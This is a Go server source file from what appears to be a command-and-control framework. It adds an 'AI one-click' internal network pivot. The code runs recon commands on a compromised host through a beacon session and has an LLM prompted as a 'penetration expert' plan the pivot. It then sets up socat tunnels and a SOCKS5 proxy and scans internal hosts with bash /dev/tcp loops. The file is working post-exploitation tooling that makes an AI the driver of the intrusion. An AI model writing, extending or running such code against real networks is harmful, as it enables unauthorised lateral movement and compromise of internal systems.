package server

// c2_tunnel_ai.go — AI one-click internal network pivoting:
//   POST /api/tools/c2/tunnel/auto     one-click pivot (fully automatic, AI driven)
//   POST /api/tools/c2/tunnel/stop     one-click stop (pre-existing, with enhanced cleanup)
//
// AI one-click flow:
//   1) Recon: pull the internal IP ranges, routing table and ARP table from the beacon
//   2) AI analysis: the LLM decides which ranges are worth pivoting into and which internal services matter
//   3) Automatic tunnel setup: SOCKS5 + target-side socat (port chosen automatically)
//   4) Connectivity check: probe internal services through the tunnel
//   5) Reporting: which ranges were pivoted and which services were found

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"os/exec"
	"strings"
	"time"
)

// ---- AI one-click pivot ----

// c2TunnelAutoPrompt has the AI analyze the network information and plan the pivot.
const c2TunnelAutoPrompt = `You are an internal network penetration expert. Based on the target machine's network information, plan an internal pivoting strategy.

Input: the target machine's network interfaces, routing table and ARP table.
Output: a strict JSON array where each element is one pivoting action:
[
  {"action":"tunnel","reason":"why this range is worth pivoting into"},
  {"action":"scan","target":"internal IP or range to scan","ports":"port list","reason":"why scan it"},
  {"action":"probe","target":"IP:port","reason":"why probe this service"}
]

Rules:
1. At most 5 actions (act conservatively)
2. At most 1 tunnel action (one SOCKS tunnel is enough)
3. Prefer scanning the common ports (22,80,443,3306,5432,6379,8080,8443) on the /24 the target machine sits in
4. If new live hosts turn up, probe their open services

` + c2UntrustedNetworkRule + `

` + c2JSONTail

// C2TunnelAction is a pivoting action planned by the AI.
type C2TunnelAction struct {
	Action string `json:"action"` // tunnel / scan / probe
	Target string `json:"target"`
	Ports  string `json:"ports"`
	Reason string `json:"reason"`
}

// TunnelAutoResult is the result of one one-click pivot run.
type TunnelAutoResult struct {
	Step   string `json:"step"`
	Detail string `json:"detail"`
	Output string `json:"output"`
	OK     bool   `json:"ok"`
}

// POST /api/tools/c2/tunnel/auto — AI one-click pivot.
func (s *Server) c2TunnelAuto(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID  string `json:"session_id"`
		Hostname   string `json:"hostname"`
		InternalIP string `json:"internal_ip"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id is required")
		return
	}

	results := []TunnelAutoResult{}

	// Step 1: recon (network interfaces + routes + ARP)
	networkInfo, err := s.c2ExecAndWait(r, b.SessionID,
		"ip -4 addr show | grep 'inet ' | grep -v '127.0.0.1'; echo '---'; ip route | head -10; echo '---'; cat /proc/net/arp 2>/dev/null | head -10")
	if err != nil {
		writeErr(w, 502, "recon failed: "+err.Error())
		return
	}
	results = append(results, TunnelAutoResult{Step: "Recon", Detail: "Network interfaces/routes/ARP", Output: truncateStr(networkInfo, 500), OK: true})

	// Step 2: AI analysis and planning
	profileID := s.reviewerProfileID()
	if profileID == 0 {
		if p, err := s.m.pg.ActiveProfile(); err == nil && p != nil {
			profileID = p.ID
		}
	}
	prov, llmCfg, ok := s.providerForProfile(profileID)
	if !ok {
		writeErr(w, 502, "LLM unavailable")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	prompt := fmt.Sprintf("Network information for target host %s (%s):\n%s\n\n%s\n\nPlan an internal pivoting strategy:", b.Hostname, b.InternalIP, truncateStr(networkInfo, 2000), c2UntrustedNetworkRule)
	aiRaw, err := streamCollectText(ctx, prov, c2TunnelAutoPrompt, prompt, collectBudget(llmCfg, defaultCollectMaxTokens))
	if err != nil {
		results = append(results, TunnelAutoResult{Step: "AI analysis", Detail: err.Error(), OK: false})
		writeJSON(w, 200, map[string]any{"data": results})
		return
	}

	// strip code fences
	aiRaw = strings.TrimSpace(aiRaw)
	if i := strings.Index(aiRaw, "["); i >= 0 {
		if j := strings.LastIndex(aiRaw, "]"); j > i {
			aiRaw = aiRaw[i : j+1]
		}
	}
	var actions []C2TunnelAction
	if err := json.Unmarshal([]byte(aiRaw), &actions); err != nil || len(actions) == 0 {
		results = append(results, TunnelAutoResult{Step: "AI analysis", Detail: "failed to parse the AI output (it may be an analytical answer)", Output: truncateStr(aiRaw, 500), OK: false})
		writeJSON(w, 200, map[string]any{"data": results})
		return
	}
	results = append(results, TunnelAutoResult{Step: "AI analysis", Detail: fmt.Sprintf("planned %d actions", len(actions)), OK: true})

	// Step 3: execute the actions
	for _, act := range actions {
		switch act.Action {
		case "tunnel":
			// establish the tunnel
			remotePort := 13400 + len(tunnelState.Tunnels)*10
			if err := s.c2TunnelDeploy(r, b.SessionID, b.Hostname, b.InternalIP, remotePort, nil); err != nil {
				results = append(results, TunnelAutoResult{Step: "Tunnel setup", Detail: err.Error(), OK: false})
				continue
			}
			if !tunnelState.SocksRunning {
				if err := s.c2SocksStart(11080); err != nil {
					results = append(results, TunnelAutoResult{Step: "SOCKS5", Detail: fmt.Sprintf("target socat :%d deployed, SOCKS5: %s", remotePort, err.Error()), OK: true})
					continue
				}
			}
			results = append(results, TunnelAutoResult{
				Step: "Tunnel setup", OK: true,
				Detail: fmt.Sprintf("SOCKS5 :%d + target socat :%d established", tunnelState.SocksPort, remotePort),
			})
			s.c2Audit(b.SessionID, b.Hostname, "tunnel_auto", "AI auto tunnel")

		case "scan":
			// internal scan (using the target machine as a jump host)
			ports := act.Ports
			if ports == "" {
				ports = "22,80,443,3306,5432,6379,8080,8443"
			}
			cmd := fmt.Sprintf(`bash -c 'for p in %s; do (echo >/dev/tcp/%s/$p) 2>/dev/null && echo "OPEN %s:$p"; done; echo SCAN-DONE'`, ports, act.Target, act.Target)
			out, err := s.c2ExecAndWait(r, b.SessionID, cmd)
			if err != nil {
				results = append(results, TunnelAutoResult{Step: "Internal scan " + act.Target, Detail: err.Error(), OK: false})
				continue
			}
			open := strings.Count(out, "OPEN")
			results = append(results, TunnelAutoResult{
				Step: "Internal scan " + act.Target, OK: true,
				Detail: fmt.Sprintf("found %d open ports", open),
				Output: truncateStr(out, 300),
			})

		case "probe":
			// probe the service
			parts := strings.SplitN(act.Target, ":", 2)
			if len(parts) != 2 {
				continue
			}
			cmd := fmt.Sprintf(`bash -c '(echo >/dev/tcp/%s/%s) 2>/dev/null && echo "ALIVE %s" || echo "DEAD %s"'`, parts[0], parts[1], act.Target, act.Target)
			out, err := s.c2ExecAndWait(r, b.SessionID, cmd)
			if err != nil {
				continue
			}
			alive := strings.Contains(out, "ALIVE")
			results = append(results, TunnelAutoResult{
				Step: "Probe " + act.Target, OK: alive,
				Detail: map[bool]string{true: "Service alive", false: "Unreachable"}[alive],
			})
		}
	}

	// summary
	tunnelState.mu.Lock()
	tunnelCount := len(tunnelState.Tunnels)
	socksPort := tunnelState.SocksPort
	socksRunning := tunnelState.SocksRunning
	tunnelState.mu.Unlock()

	summary := fmt.Sprintf("Done: SOCKS5 %s (:%d), %d tunnels. Point your browser at socks5://127.0.0.1:%d to pivot into the internal network.",
		map[bool]string{true: "running", false: "not started"}[socksRunning], socksPort, tunnelCount, socksPort)
	if socksRunning {
		results = append(results, TunnelAutoResult{Step: "Done", Detail: summary, OK: true})
	}

	writeJSON(w, 200, map[string]any{"data": results})
}

// POST /api/tools/c2/tunnel/stop (enhanced: clear all socat/gost + reset state to zero)
func (s *Server) c2TunnelStopEnhanced(w http.ResponseWriter, r *http.Request) {
	// kill the target-side socat
	for _, t := range tunnelState.Tunnels {
		if t.Status == "active" {
			_, _ = s.c2ExecAndWait(r, t.SessionID, fmt.Sprintf("pkill -f 'TCP-LISTEN:%d' 2>/dev/null; echo OK", t.RemotePort))
			s.c2Audit(t.SessionID, t.Hostname, "tunnel_stop", "")
		}
	}
	// kill the platform side
	c2SocksStop()
	tunnelState.Tunnels = nil
	// extra cleanup of leftover socat
	_ = execCommand("pkill", "-f", "socat.*TCP-LISTEN:13")
	writeJSON(w, 200, map[string]any{"ok": true, "message": "All tunnels stopped and cleaned up"})
}

// execCommand is a thin wrapper.
func execCommand(name string, args ...string) error {
	cmd := exec.Command(name, args...)
	return cmd.Run()
}
